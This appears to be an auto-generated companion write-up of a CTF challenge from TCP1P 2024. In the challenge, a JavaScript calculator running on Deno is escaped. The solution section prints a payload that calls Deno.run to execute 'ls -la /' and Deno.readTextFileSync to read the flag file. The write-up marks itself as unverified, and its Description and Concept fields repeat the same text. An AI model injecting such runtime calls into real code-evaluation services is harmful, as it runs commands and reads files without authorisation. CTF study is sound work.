# Denis JS (old)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0506D167AAC352CC`
> Repository: patorsiang/ctf-writeups
> Original path: events/2024/tcp1p/misc/denis-js-old/README.md
> Source: https://github.com/patorsiang/ctf-writeups/blob/035b7b41773f74bca12eb1cda7b3facfa567966b/events/2024/tcp1p/misc/denis-js-old/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** TCP1P 2024
**Difficulty:** 

## Description

Author: Dimas & ayapi Hello guys, Denis just make a simple calculator in js, can you try it?

## Concept

Author: Dimas & ayapi Hello guys, Denis just make a simple calculator in js, can you try it?

## Objective

Reproduce the documented solution for Denis JS (old) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution Walkthrough

## Tools

netcat, file, docker

## Phases

### exploitation: Solution Walkthrough

Perform the documented Solution Walkthrough step.

```js
Deno["run"]({ cmd: ["ls", "-la", "/"], stdout: "piped" }).output().then(output => { console.log(new TextDecoder().decode(output));});

console.log(Deno.readTextFileSync("/flag-<REDACTED_HASH>"));
```

## Lessons Learned

- In JavaScript sandbox challenges, identify the runtime first.
- Runtime-specific APIs can matter more than language syntax.

## Source

- Repository: `patorsiang/ctf-writeups`
- Path: `events/2024/tcp1p/misc/denis-js-old/README.md`
- Commit: `035b7b41773f74bca12eb1cda7b3facfa567966b`
- URL: https://github.com/patorsiang/ctf-writeups/blob/035b7b41773f74bca12eb1cda7b3facfa567966b/events/2024/tcp1p/misc/denis-js-old/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
